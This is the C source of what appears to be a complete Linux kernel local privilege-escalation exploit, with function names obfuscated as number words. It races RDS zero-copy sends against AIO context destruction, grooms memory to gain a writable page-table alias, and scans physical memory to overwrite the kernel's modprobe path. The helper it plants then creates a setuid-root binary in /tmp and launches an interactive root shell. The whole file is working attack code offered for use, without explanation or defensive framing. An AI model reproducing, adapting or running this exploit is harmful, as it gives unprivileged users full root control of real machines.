#define _GNU_SOURCE

#include <arpa/inet.h>
#include <errno.h>
#include <fcntl.h>
#include <linux/aio_abi.h>
#include <linux/rds.h>
#include <netinet/in.h>
#include <pthread.h>
#include <sched.h>
#include <signal.h>
#include <stdatomic.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/resource.h>
#include <sys/socket.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <sys/wait.h>
#include <time.h>
#include <unistd.h>

#ifndef MSG_ZEROCOPY
#define MSG_ZEROCOPY 0x4000000
#endif
#ifndef SO_ZEROCOPY
#define SO_ZEROCOPY 60
#endif
#ifndef MADV_COLLAPSE
#define MADV_COLLAPSE 25
#endif

#define PAGE_SIZE_4K 4096UL
#define PMD_SIZE_2M (2UL << 20)
#define PUD_SIZE_1G (1UL << 30)
#define PTE_ENTRIES (PAGE_SIZE_4K / sizeof(uint64_t))
#define X86_PTE_PRESENT_USER UINT64_C(0x5)
#define PTE_PFN_MASK UINT64_C(0x000ffffffffff000)

#define ORACLE_MEMLOCK_LIMIT (32UL * 1024UL)
#define ORACLE_MAX_ATTEMPTS 8U

#define AIO_EVENTS 32768U
#define AIO_GROOM_PAGES 32U
#define AIO_GROOM_SIZE (AIO_GROOM_PAGES * PAGE_SIZE_4K)
#define AIO_VICTIM_FILL_BYTE 0x41
#define LRU_DRAIN_PAGES 64U
#define LRU_PAD_PAGES (AIO_GROOM_PAGES - 1U)
#define LRU_REFAULT_ROUNDS 3U

#define RDS_SEND_BUFFER_SIZE AIO_GROOM_SIZE
#define RDS_PAYLOAD_SIZE PAGE_SIZE_4K
#define RDS_ZCOPY_COOKIE UINT32_C(1)
#define RDS_DESTINATION_IPV4 UINT32_C(0xc0000201)
#define RDS_DESTINATION_PORT 40001U
#define RDS_QUEUE_FILL_BYTE 0x46
#define SOCKET_SNDBUF_ACCOUNTING_FACTOR 2
#define SEND_TIMEOUT_USEC 250000
#define SEND_DELAY_NS 100000ULL
#define RCU_SETTLE_USEC 100000
#define NS_PER_SECOND 1000000000ULL

#define PTE_SEPARATOR_EVENTS 128U
#define PTE_SEPARATOR_PAGES 3U
#define PTE_SEPARATOR_FILL_BYTE 0xc1
#define PTE_FIRST_BATCH_CANDIDATES 32U
#define PTE_SECOND_BATCH_CANDIDATES 28U
#define PTE_CANDIDATES \
	(PTE_FIRST_BATCH_CANDIDATES + PTE_SECOND_BATCH_CANDIDATES)
#define PTE_SENTINEL_COUNT 1U
#define PTE_STACK_PAGES (PTE_SENTINEL_COUNT + PTE_CANDIDATES)
#define PTE_RANGE_FILL_BASE 0x20U
#define PTE_SENTINEL_FILL_BYTE 0x1f
#define BRIDGE_SIZE (PTE_STACK_PAGES * PMD_SIZE_2M)

#define PHYS_SCAN_LOW_START (16ULL << 20)
#define PHYS_SCAN_LOW_END (512ULL << 20)
#define PHYS_SCAN_STEP (PMD_SIZE_2M - PAGE_SIZE_4K)

#define MODPROBE_DEFAULT "/sbin/modprobe"
#define MODPROBE_HELPER "/tmp/.cve43502-mp"
#define MODPROBE_PATH_CAPACITY 256U
#define MODPROBE_PATCH_BYTES sizeof(MODPROBE_HELPER)
#define ROOT_SHELL "/tmp/.cve43502-root"
#define UNKNOWN_BINARY "/tmp/.cve43502-unknown"
#define FILE_COPY_BUFFER_SIZE (64U * 1024U)
#define EXECUTABLE_MODE 0755
#define SETUID_ROOT_MODE 04755

#define SYSCHK(call)                                                         \
	do {                                                                   \
		if ((call) == -1)                                              \
			_exit(1);                                              \
	} while (0)

#define PTHREADCHK(call)                                                     \
	do {                                                                   \
		int pthread_error = (call);                                     \
		if (pthread_error) {                                            \
			errno = pthread_error;                                  \
			_exit(1);                                               \
		}                                                              \
	} while (0)

static aio_context_t victim_aio_ctx;
static atomic_int sender_go;
static atomic_int destroyer_ready;
static atomic_int destroy_done;
static atomic_int destroy_errno;
static pthread_t sender_thread;
static unsigned char *victim_ring;
static unsigned char *lru_layout;
static volatile unsigned char lru_touch_sink;
static unsigned char *bridge_base;
static uint64_t *writable_pte_alias;
static unsigned char *physical_window;
static uint64_t physical_pte_flags;
static int sender_cpu;
static int destroyer_cpu;

static void one(int signal_number)
{
	(void)signal_number;
}

static uint64_t two(void)
{
	struct timespec ts;

	SYSCHK(clock_gettime(CLOCK_MONOTONIC, &ts));
	return (uint64_t)ts.tv_sec * NS_PER_SECOND + (uint64_t)ts.tv_nsec;
}

static void three(int cpu)
{
	cpu_set_t set;

	CPU_ZERO(&set);
	CPU_SET(cpu, &set);
	SYSCHK(sched_setaffinity(0, sizeof(set), &set));
}

static void four(void)
{
	cpu_set_t allowed;

	SYSCHK(sched_getaffinity(0, sizeof(allowed), &allowed));
	sender_cpu = -1;
	destroyer_cpu = -1;
	for (int cpu = 0; cpu < CPU_SETSIZE; cpu++) {
		if (!CPU_ISSET(cpu, &allowed))
			continue;
		if (sender_cpu == -1) {
			sender_cpu = cpu;
		} else {
			destroyer_cpu = sender_cpu;
			sender_cpu = cpu;
		}
	}
	if (destroyer_cpu == -1)
		_exit(1);
}

static void five(unsigned char *control, size_t *length)
{
	struct cmsghdr *cmsg = (struct cmsghdr *)control;
	uint32_t cookie = RDS_ZCOPY_COOKIE;

	cmsg->cmsg_level = SOL_RDS;
	cmsg->cmsg_type = RDS_CMSG_ZCOPY_COOKIE;
	cmsg->cmsg_len = CMSG_LEN(sizeof(cookie));
	memcpy(CMSG_DATA(cmsg), &cookie, sizeof(cookie));
	*length = CMSG_SPACE(sizeof(cookie));
}

static int six(int fd, const struct sockaddr_in *destination)
{
	unsigned char *filler;
	ssize_t sent;

	filler = malloc(RDS_SEND_BUFFER_SIZE);
	if (!filler)
		return -1;
	memset(filler, RDS_QUEUE_FILL_BYTE, RDS_SEND_BUFFER_SIZE);
	sent = sendto(fd, filler, RDS_SEND_BUFFER_SIZE, MSG_DONTWAIT,
		      (const struct sockaddr *)destination, sizeof(*destination));
	free(filler);
	return sent == (ssize_t)RDS_SEND_BUFFER_SIZE ? 0 : -1;
}

static int seven(const struct sockaddr_in *source,
			   const struct sockaddr_in *destination)
{
	struct timeval timeout = { .tv_usec = SEND_TIMEOUT_USEC };
	int transport = RDS_TRANS_TCP;
	int send_buffer = RDS_SEND_BUFFER_SIZE;
	int effective_send_buffer = 0;
	socklen_t option_length = sizeof(effective_send_buffer);
	int one = 1;
	int fd;

	fd = socket(AF_RDS, SOCK_SEQPACKET, 0);
	if (fd == -1)
		return -1;
	if (setsockopt(fd, SOL_RDS, SO_RDS_TRANSPORT, &transport,
		       sizeof(transport)) == -1 ||
	    setsockopt(fd, SOL_SOCKET, SO_SNDBUF, &send_buffer,
		       sizeof(send_buffer)) == -1 ||
	    getsockopt(fd, SOL_SOCKET, SO_SNDBUF, &effective_send_buffer,
		       &option_length) == -1 ||
	    effective_send_buffer !=
		    SOCKET_SNDBUF_ACCOUNTING_FACTOR * RDS_SEND_BUFFER_SIZE ||
	    setsockopt(fd, SOL_SOCKET, SO_SNDTIMEO, &timeout,
		       sizeof(timeout)) == -1 ||
	    setsockopt(fd, SOL_SOCKET, SO_ZEROCOPY, &one, sizeof(one)) == -1 ||
	    bind(fd, (const struct sockaddr *)source, sizeof(*source)) == -1 ||
	    six(fd, destination) == -1) {
		close(fd);
		return -1;
	}
	return fd;
}

static int eight(void)
{
	struct rlimit limit = {
		.rlim_cur = ORACLE_MEMLOCK_LIMIT,
		.rlim_max = ORACLE_MEMLOCK_LIMIT,
	};
	struct sockaddr_in source = {
		.sin_family = AF_INET,
		.sin_addr.s_addr = htonl(INADDR_LOOPBACK),
	};
	struct sockaddr_in destination = {
		.sin_family = AF_INET,
		.sin_addr.s_addr = htonl(RDS_DESTINATION_IPV4),
		.sin_port = htons(RDS_DESTINATION_PORT),
	};
	unsigned char control[CMSG_SPACE(sizeof(uint32_t))] = { 0 };
	struct iovec iov = { .iov_base = NULL, .iov_len = PAGE_SIZE_4K };
	struct msghdr message = {
		.msg_name = &destination,
		.msg_namelen = sizeof(destination),
		.msg_iov = &iov,
		.msg_iovlen = 1,
		.msg_control = control,
		.msg_controllen = sizeof(control),
	};
	unsigned char *payload;
	size_t control_length;
	int fd;
	int eagains = 0;

	if (setrlimit(RLIMIT_MEMLOCK, &limit) == -1)
		return -1;
	fd = seven(&source, &destination);
	if (fd == -1)
		return -1;

	payload = mmap(NULL, PAGE_SIZE_4K, PROT_READ | PROT_WRITE,
		       MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
	if (payload == MAP_FAILED)
		return -1;
	memset(payload, 'A', PAGE_SIZE_4K);
	iov.iov_base = payload;

	five(control, &control_length);
	message.msg_controllen = control_length;

	for (unsigned int attempt = 0; attempt < ORACLE_MAX_ATTEMPTS;
	     attempt++) {
		ssize_t sent;
		int error;

		errno = 0;
		sent = sendmsg(fd, &message, MSG_ZEROCOPY | MSG_DONTWAIT);
		error = errno;
		if (sent >= 0)
			return -1;
		if (error == EAGAIN) {
			eagains++;
			continue;
		}
		if (error == ENOMEM)
			return 1;
		return -1;
	}
	return eagains == ORACLE_MAX_ATTEMPTS ? 0 : -1;
}

static int nine(void)
{
	pid_t child;
	int status;

	child = fork();
	if (child == -1)
		return -1;
	if (child == 0) {
		int result = eight();

		_exit(result == 1 ? 0 : result == 0 ? 2 : 1);
	}
	if (waitpid(child, &status, 0) == -1)
		return -1;
	if (!WIFEXITED(status))
		return -1;
	if (WEXITSTATUS(status) == 0)
		return 1;
	if (WEXITSTATUS(status) == 2)
		return 0;
	return -1;
}

static void *ten(void *unused)
{
	uint64_t start;
	long ret;
	int saved_errno;

	(void)unused;
	three(destroyer_cpu);
	atomic_store_explicit(&destroyer_ready, 1, memory_order_release);
	while (!atomic_load_explicit(&sender_go, memory_order_acquire))
		;
	start = two();
	while (two() - start < SEND_DELAY_NS)
		;
	errno = 0;
	ret = syscall(SYS_io_destroy, victim_aio_ctx);
	saved_errno = errno;
	atomic_store_explicit(&destroy_errno, saved_errno, memory_order_release);
	atomic_store_explicit(&destroy_done, ret == 0, memory_order_release);
	usleep(RCU_SETTLE_USEC);
	PTHREADCHK(pthread_kill(sender_thread, SIGUSR1));
	return NULL;
}

static void eleven(unsigned char *area, size_t pages)
{
	unsigned char value = 0;

	for (size_t page = 0; page < pages; page++)
		value ^= *(volatile unsigned char *)(area + page * PAGE_SIZE_4K);
	lru_touch_sink = value;
}

static void twelve(void)
{
	aio_context_t context = 0;
	unsigned char *flush;

	if (syscall(SYS_io_setup, AIO_EVENTS, &context) == -1)
		_exit(1);
	lru_layout = (unsigned char *)(uintptr_t)context;
	eleven(lru_layout, LRU_PAD_PAGES + 1);

	for (unsigned int round = 0; round < LRU_REFAULT_ROUNDS; round++) {
		SYSCHK(madvise(victim_ring + PAGE_SIZE_4K, PAGE_SIZE_4K,
			       MADV_DONTNEED));
		SYSCHK(madvise(lru_layout, AIO_GROOM_SIZE, MADV_DONTNEED));
		eleven(victim_ring + PAGE_SIZE_4K, 1);
		eleven(lru_layout, LRU_PAD_PAGES + 1);
	}

	SYSCHK(madvise(lru_layout + PAGE_SIZE_4K,
		       LRU_PAD_PAGES * PAGE_SIZE_4K, MADV_COLD));
	SYSCHK(madvise(victim_ring + PAGE_SIZE_4K, PAGE_SIZE_4K, MADV_COLD));
	SYSCHK(madvise(lru_layout, PAGE_SIZE_4K, MADV_COLD));
	flush = mmap(NULL, PAGE_SIZE_4K, PROT_NONE,
		     MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
	if (flush == MAP_FAILED)
		_exit(1);
	SYSCHK(madvise(flush, PAGE_SIZE_4K, MADV_COLD));
	SYSCHK(munmap(flush, PAGE_SIZE_4K));
}

static void thirteen(void)
{
	unsigned char *drain;

	victim_aio_ctx = 0;
	if (syscall(SYS_io_setup, AIO_EVENTS, &victim_aio_ctx) == -1)
		_exit(1);
	victim_ring = (unsigned char *)(uintptr_t)victim_aio_ctx;
	for (size_t offset = 0; offset < AIO_GROOM_SIZE;
	     offset += PAGE_SIZE_4K) {
		volatile unsigned char value = victim_ring[offset];

		(void)value;
		if (offset)
			memset(victim_ring + offset, AIO_VICTIM_FILL_BYTE,
			       PAGE_SIZE_4K);
	}

	drain = mmap(NULL, LRU_DRAIN_PAGES * PAGE_SIZE_4K,
		     PROT_READ | PROT_WRITE, MAP_PRIVATE | MAP_ANONYMOUS,
		     -1, 0);
	if (drain == MAP_FAILED)
		_exit(1);
	for (size_t page = 0; page < LRU_DRAIN_PAGES; page++)
		drain[page * PAGE_SIZE_4K] = (unsigned char)page;
	SYSCHK(munmap(drain, LRU_DRAIN_PAGES * PAGE_SIZE_4K));
	twelve();
}

static int fourteen(unsigned char *control,
				     size_t control_length)
{
	struct sockaddr_in source = {
		.sin_family = AF_INET,
		.sin_addr.s_addr = htonl(INADDR_LOOPBACK),
	};
	struct sockaddr_in destination = {
		.sin_family = AF_INET,
		.sin_addr.s_addr = htonl(RDS_DESTINATION_IPV4),
		.sin_port = htons(RDS_DESTINATION_PORT),
	};
	struct iovec iov = {
		.iov_base = NULL,
		.iov_len = RDS_PAYLOAD_SIZE,
	};
	struct msghdr message = {
		.msg_name = &destination,
		.msg_namelen = sizeof(destination),
		.msg_iov = &iov,
		.msg_iovlen = 1,
		.msg_control = control,
		.msg_controllen = control_length,
	};
	pthread_t destroyer;
	ssize_t sent;
	int saved_errno;
	int done_at_return;
	int rds_fd;

	thirteen();
	iov.iov_base = victim_ring + PAGE_SIZE_4K;
	rds_fd = seven(&source, &destination);
	if (rds_fd == -1)
		return 0;

	sender_thread = pthread_self();
	atomic_store(&sender_go, 0);
	atomic_store(&destroyer_ready, 0);
	atomic_store(&destroy_done, 0);
	atomic_store(&destroy_errno, 0);
	PTHREADCHK(pthread_create(&destroyer, NULL, ten, NULL));
	while (!atomic_load_explicit(&destroyer_ready, memory_order_acquire))
		;

	atomic_store_explicit(&sender_go, 1, memory_order_release);
	errno = 0;
	sent = sendmsg(rds_fd, &message, MSG_ZEROCOPY);
	saved_errno = errno;
	done_at_return = atomic_load_explicit(&destroy_done,
					      memory_order_acquire);
	PTHREADCHK(pthread_join(destroyer, NULL));

	return sent == -1 && saved_errno == EINTR && done_at_return;
}

static void fifteen(void)
{
	void *reservation;
	uintptr_t aligned;
	size_t reservation_size = 2 * PUD_SIZE_1G;
	volatile unsigned char value;

	reservation = mmap(NULL, reservation_size, PROT_NONE,
			   MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
	if (reservation == MAP_FAILED)
		_exit(1);
	aligned = ((uintptr_t)reservation + PUD_SIZE_1G - 1) &
		  ~(PUD_SIZE_1G - 1);
	if (aligned > (uintptr_t)reservation)
		SYSCHK(munmap(reservation, aligned - (uintptr_t)reservation));
	if (aligned + PUD_SIZE_1G <
	    (uintptr_t)reservation + reservation_size)
		SYSCHK(munmap((void *)(aligned + PUD_SIZE_1G),
			      (uintptr_t)reservation + reservation_size -
			      (aligned + PUD_SIZE_1G)));
	bridge_base = (unsigned char *)aligned;
	SYSCHK(mprotect(bridge_base, BRIDGE_SIZE, PROT_READ));
	SYSCHK(madvise(bridge_base, BRIDGE_SIZE, MADV_NOHUGEPAGE));

	value = bridge_base[0];
	(void)value;
	SYSCHK(madvise(bridge_base, PAGE_SIZE_4K, MADV_DONTNEED));
}

static unsigned char *sixteen(unsigned int candidate)
{
	return bridge_base +
	       (PTE_SENTINEL_COUNT + candidate) * PMD_SIZE_2M;
}

static void seventeen(unsigned int first,
					 unsigned int count)
{
	for (unsigned int candidate = first;
	     candidate < first + count; candidate++) {
		volatile unsigned char value = sixteen(candidate)[0];

		(void)value;
	}
}

static void eighteen(void)
{
	aio_context_t context = 0;
	unsigned char *ring;

	if (syscall(SYS_io_setup, PTE_SEPARATOR_EVENTS, &context) == -1)
		_exit(1);
	ring = (unsigned char *)(uintptr_t)context;
	memset(ring + PAGE_SIZE_4K, PTE_SEPARATOR_FILL_BYTE, PAGE_SIZE_4K);
}

static int nineteen(unsigned char *range, unsigned char fill_byte)
{
	for (size_t offset = 0; offset < PMD_SIZE_2M;
	     offset += PAGE_SIZE_4K)
		range[offset] = fill_byte;
	SYSCHK(madvise(range, PMD_SIZE_2M, MADV_HUGEPAGE));
	return madvise(range, PMD_SIZE_2M, MADV_COLLAPSE) == 0;
}

static void twenty(void)
{
	unsigned int collapsed = 0;

	SYSCHK(mprotect(bridge_base, BRIDGE_SIZE, PROT_READ | PROT_WRITE));
	for (unsigned int candidate = 1;
	     candidate < PTE_CANDIDATES; candidate++) {
		if (nineteen(sixteen(candidate),
				   (unsigned char)(PTE_RANGE_FILL_BASE +
						   candidate)))
			collapsed++;
	}

	if (nineteen(bridge_base, PTE_SENTINEL_FILL_BYTE))
		collapsed++;

	if (nineteen(sixteen(0), PTE_RANGE_FILL_BASE))
		collapsed++;

	if (collapsed != PTE_STACK_PAGES)
		_exit(1);
}

static void twentyone(void)
{
	SYSCHK(madvise(lru_layout + LRU_PAD_PAGES * PAGE_SIZE_4K,
		       PAGE_SIZE_4K, MADV_PAGEOUT));
}

static int twentytwo(const uint64_t *entries)
{
	uint64_t first_pfn = entries[0] & PTE_PFN_MASK;

	if ((entries[0] & X86_PTE_PRESENT_USER) != X86_PTE_PRESENT_USER)
		return 0;
	for (size_t entry = 1; entry < PTE_ENTRIES; entry++) {
		if ((entries[entry] & X86_PTE_PRESENT_USER) !=
			    X86_PTE_PRESENT_USER ||
		    (entries[entry] & PTE_PFN_MASK) !=
			    first_pfn + entry * PAGE_SIZE_4K)
			return 0;
	}
	return 1;
}

static uint64_t *twentythree(size_t *page_index)
{
	for (size_t page = 1; page < LRU_PAD_PAGES; page++) {
		uint64_t *entries =
			(uint64_t *)(lru_layout + page * PAGE_SIZE_4K);

		if (!twentytwo(entries))
			continue;
		*page_index = page;
		return entries;
	}
	return NULL;
}

static int twentyfour(uint64_t *entry,
				      unsigned char *range)
{
	if (!entry)
		return 0;
	writable_pte_alias =
		(uint64_t *)((uintptr_t)entry & ~(PAGE_SIZE_4K - 1));
	physical_window = range;
	physical_pte_flags = writable_pte_alias[0] & ~PTE_PFN_MASK;
	return 1;
}

static int twentyfive(void)
{
	for (unsigned int split = 0; split < PTE_STACK_PAGES; split++) {
		int candidate = (int)PTE_CANDIDATES - 1 - (int)split;
		unsigned char *range = candidate >= 0 ?
			sixteen((unsigned int)candidate) : bridge_base;
		uint64_t *entry;
		size_t page = 0;

		SYSCHK(mprotect(range + PAGE_SIZE_4K, PAGE_SIZE_4K,
				PROT_READ));
		entry = twentythree(&page);
		if (twentyfour(entry, range))
			return 1;
	}
	return 0;
}

static void twentysix(int fd, const void *buffer, size_t length)
{
	const unsigned char *cursor = buffer;

	while (length) {
		ssize_t written = write(fd, cursor, length);

		if (written == -1) {
			if (errno == EINTR)
				continue;
			return;
		}
		cursor += written;
		length -= (size_t)written;
	}
}

static void twentyseven(const char *path, const void *data, size_t length,
			mode_t mode)
{
	int fd;

	if (unlink(path) == -1 && errno != ENOENT)
		_exit(1);
	fd = open(path, O_WRONLY | O_CREAT | O_EXCL | O_CLOEXEC, mode);
	if (fd == -1)
		_exit(1);
	twentysix(fd, data, length);
	SYSCHK(fchmod(fd, mode));
	SYSCHK(close(fd));
}

static void twentyeight(const char *source, const char *destination)
{
	unsigned char buffer[FILE_COPY_BUFFER_SIZE];
	int input;
	int output;

	if (unlink(destination) == -1 && errno != ENOENT)
		_exit(1);
	input = open(source, O_RDONLY | O_CLOEXEC);
	if (input == -1)
		_exit(1);
	output = open(destination,
		      O_WRONLY | O_CREAT | O_EXCL | O_CLOEXEC,
		      EXECUTABLE_MODE);
	if (output == -1)
		_exit(1);
	for (;;) {
		ssize_t length = read(input, buffer, sizeof(buffer));

		if (length == -1) {
			if (errno == EINTR)
				continue;
			_exit(1);
		}
		if (!length)
			break;
		twentysix(output, buffer, (size_t)length);
	}
	SYSCHK(fchmod(output, EXECUTABLE_MODE));
	SYSCHK(close(output));
	SYSCHK(close(input));
}

static void twentynine(void)
{
	static const unsigned char unknown[] = { 0xff, 0xff, 0xff, 0xff };

	twentyeight("/proc/self/exe", MODPROBE_HELPER);
	twentyeight("/proc/self/exe", ROOT_SHELL);
	twentyseven(UNKNOWN_BINARY, unknown, sizeof(unknown), EXECUTABLE_MODE);
}

static int thirty(void)
{
	struct stat status;

	return !stat(ROOT_SHELL, &status) && S_ISREG(status.st_mode) &&
	       status.st_uid == 0 && (status.st_mode & S_ISUID);
}

static int thirtyone(void)
{
	pid_t child;

	child = vfork();
	if (child == -1)
		return -1;
	if (!child) {
		execl(UNKNOWN_BINARY, UNKNOWN_BINARY, NULL);
		_exit(errno == ENOEXEC ? 0 : 127);
	}
	if (waitpid(child, NULL, 0) == -1)
		return -1;
	return 0;
}

static int thirtytwo(const char *expected)
{
	char path[MODPROBE_PATH_CAPACITY];
	ssize_t length;
	int fd;

	fd = open("/proc/sys/kernel/modprobe", O_RDONLY | O_CLOEXEC);
	if (fd == -1)
		return -1;
	length = read(fd, path, sizeof(path) - 1);
	close(fd);
	if (length < 0)
		return -1;
	while (length && (path[length - 1] == '\n' || path[length - 1] == '\r'))
		length--;
	path[length] = '\0';
	return !strcmp(path, expected);
}

static void thirtythree(size_t offset,
				       const unsigned char *saved)
{
	memcpy(physical_window + offset, saved, MODPROBE_PATCH_BYTES);
	atomic_thread_fence(memory_order_seq_cst);
}

static void thirtyfour(uint64_t physical)
{
	SYSCHK(mprotect(physical_window, PMD_SIZE_2M, PROT_NONE));
	SYSCHK(mprotect(physical_window, PMD_SIZE_2M,
			PROT_READ | PROT_WRITE));
	for (size_t entry = 0; entry < PTE_ENTRIES; entry++) {
		uint64_t pte = ((physical + entry * PAGE_SIZE_4K) &
				PTE_PFN_MASK) | physical_pte_flags;

		__atomic_store_n(&writable_pte_alias[entry], pte,
				 __ATOMIC_RELAXED);
	}
	atomic_thread_fence(memory_order_seq_cst);
}

static int thirtyfive(size_t start, size_t *offset)
{
	const size_t path_length = sizeof(MODPROBE_DEFAULT) - 1;

	for (size_t current = start;
	     current + MODPROBE_PATH_CAPACITY <= PMD_SIZE_2M; current++) {
		if (memcmp(physical_window + current, MODPROBE_DEFAULT,
			   path_length) ||
		    physical_window[current + path_length])
			continue;
		for (size_t tail = path_length + 1;
		     tail < MODPROBE_PATH_CAPACITY; tail++) {
			if (physical_window[current + tail])
				goto next;
		}
		*offset = current;
		return 1;
next:
		continue;
	}
	return 0;
}

static void thirtysix(void)
{
	if (chown(ROOT_SHELL, 0, 0) == -1)
		_exit(1);
	if (chmod(ROOT_SHELL, SETUID_ROOT_MODE) == -1)
		_exit(1);
	_exit(0);
}

static void thirtyseven(int input_fd)
{
	enum { CHECK_START, DISCARD_BANNER, SKIP_BLANK_LINE, FORWARD } state =
		CHECK_START;
	static const char start_marker[] = "BusyBox v";
	static const char end_marker[] =
		"Enter 'help' for a list of built-in commands.";
	unsigned char buffer[4096];
	unsigned char pending[128];
	size_t pending_len = 0;
	char line[256];
	size_t line_len = 0;

	for (;;) {
		ssize_t length = read(input_fd, buffer, sizeof(buffer));
		size_t position = 0;

		if (length == 0)
			break;
		if (length < 0) {
			if (errno == EINTR)
				continue;
			break;
		}
		while (position < (size_t)length) {
			unsigned char character;

			if (state == FORWARD) {
				twentysix(STDOUT_FILENO, buffer + position,
					  (size_t)length - position);
				break;
			}
			character = buffer[position++];
			if (state == CHECK_START) {
				size_t text_start = 0;
				size_t text_length;

				pending[pending_len++] = character;
				while (text_start < pending_len &&
				       (pending[text_start] == '\n' ||
					pending[text_start] == '\r'))
					text_start++;
				text_length = pending_len - text_start;
				if (text_length > 0) {
					size_t compare = text_length <
						sizeof(start_marker) - 1 ?
						text_length :
						sizeof(start_marker) - 1;

					if (memcmp(pending + text_start,
						   start_marker, compare)) {
						twentysix(STDOUT_FILENO, pending,
							  pending_len);
						pending_len = 0;
						state = FORWARD;
						continue;
					}
					if (text_length >=
					    sizeof(start_marker) - 1) {
						pending_len = 0;
						line_len = 0;
						state = DISCARD_BANNER;
					}
				}
				if (pending_len >= sizeof(pending)) {
					twentysix(STDOUT_FILENO, pending,
						  pending_len);
					pending_len = 0;
					state = FORWARD;
				}
			} else if (state == DISCARD_BANNER) {
				if (character == '\n') {
					line[line_len] = '\0';
					if (strstr(line, end_marker))
						state = SKIP_BLANK_LINE;
					line_len = 0;
				} else if (line_len < sizeof(line) - 1) {
					line[line_len++] = (char)character;
				}
			} else {
				if (character == '\n' || character == '\r')
					continue;
				state = FORWARD;
				twentysix(STDOUT_FILENO, &character, 1);
				if (position < (size_t)length) {
					twentysix(STDOUT_FILENO,
						  buffer + position,
						  (size_t)length - position);
					position = (size_t)length;
				}
			}
		}
	}
	if (pending_len)
		twentysix(STDOUT_FILENO, pending, pending_len);
}

static void thirtyeight(void)
{
	int controlling_tty;
	int output_pipe[2];
	pid_t filter;

	if (setgid(0) == -1 || setuid(0) == -1)
		_exit(1);
	setenv("PS1", "# ", 1);

	controlling_tty = open("/dev/tty", O_RDWR | O_NOCTTY | O_CLOEXEC);
	if (controlling_tty == -1) {
		setsid();
		controlling_tty = open("/dev/ttyS0",
				       O_RDWR | O_NOCTTY | O_CLOEXEC);
		if (controlling_tty == -1)
			controlling_tty = open("/dev/console",
					       O_RDWR | O_NOCTTY | O_CLOEXEC);
		if (controlling_tty != -1) {
			ioctl(controlling_tty, TIOCSCTTY, 0);
			close(controlling_tty);
		}
	} else {
		close(controlling_tty);
	}

	if (pipe(output_pipe) == -1)
		_exit(1);
	fflush(NULL);
	filter = fork();
	if (filter == -1)
		_exit(1);
	if (filter == 0) {
		close(output_pipe[1]);
		thirtyseven(output_pipe[0]);
		_exit(0);
	}
	close(output_pipe[0]);
	dup2(output_pipe[1], STDOUT_FILENO);
	dup2(output_pipe[1], STDERR_FILENO);
	if (output_pipe[1] > STDERR_FILENO)
		close(output_pipe[1]);
	execl("/bin/sh", "sh", "-i", NULL);
	_exit(127);
}

static void thirtynine(void)
{
	pid_t child;
	int status;

	puts("success!");
	fflush(stdout);
	child = vfork();
	if (child == -1)
		_exit(1);
	if (!child) {
		execl(ROOT_SHELL, ROOT_SHELL, "-p", NULL);
		_exit(127);
	}
	if (waitpid(child, &status, 0) == -1)
		_exit(1);

	for (;;)
		pause();
}

static void forty(size_t offset)
{
	unsigned char saved[MODPROBE_PATCH_BYTES];
	int active;

	memcpy(saved, physical_window + offset, sizeof(saved));
	memcpy(physical_window + offset, MODPROBE_HELPER,
	       sizeof(MODPROBE_HELPER));
	atomic_thread_fence(memory_order_seq_cst);

	active = thirtytwo(MODPROBE_HELPER);
	if (active != 1) {
		thirtythree(offset, saved);
		return;
	}
	if (thirtyone() == -1) {
		thirtythree(offset, saved);
		_exit(1);
	}
	if (thirty()) {
		thirtythree(offset, saved);
		if (thirtytwo(MODPROBE_DEFAULT) == 1)
			thirtynine();
		_exit(1);
	}
	thirtythree(offset, saved);
}

static void fortyone(void)
{
	uint64_t last = PHYS_SCAN_LOW_END - PMD_SIZE_2M;
	uint64_t physical = PHYS_SCAN_LOW_START;

	for (;;) {
		size_t cursor = 0;
		size_t offset;

		thirtyfour(physical);
		while (thirtyfive(cursor, &offset)) {
			forty(offset);
			cursor = offset + 1;
		}
		if (physical == last)
			break;
		physical += PHYS_SCAN_STEP;
		if (physical > last)
			physical = last;
	}
	_exit(1);
}

static void fortytwo(void)
{
	_Static_assert(MODPROBE_PATCH_BYTES <= MODPROBE_PATH_CAPACITY,
		       "modprobe helper path is too long");
	twentynine();
	fortyone();
}

int main(int argc, char **argv)
{
	struct sigaction action = {
		.sa_handler = one,
	};
	unsigned char control[CMSG_SPACE(sizeof(uint32_t))] = { 0 };
	size_t control_length;
	int verdict;

	if (argc > 0 && !strcmp(argv[0], MODPROBE_HELPER) && geteuid() == 0)
		thirtysix();

	if (argc > 0 && !strcmp(argv[0], ROOT_SHELL) && geteuid() == 0)
		thirtyeight();

	setvbuf(stdout, NULL, _IOLBF, 0);
	puts("testing...");

	verdict = nine();
	if (verdict != 1) {
		puts("not vulnerable");
		return verdict == 0 ? 0 : 1;
	}

	sigemptyset(&action.sa_mask);
	SYSCHK(sigaction(SIGUSR1, &action, NULL));
	four();
	three(sender_cpu);
	fifteen();
	five(control, &control_length);

	if (!fourteen(control, control_length))
		_exit(1);

	seventeen(0, PTE_FIRST_BATCH_CANDIDATES);
	eighteen();
	seventeen(PTE_FIRST_BATCH_CANDIDATES,
				     PTE_SECOND_BATCH_CANDIDATES);
	twenty();
	twentyone();
	if (!twentyfive())
		_exit(1);
	fortytwo();
	return 0;
}
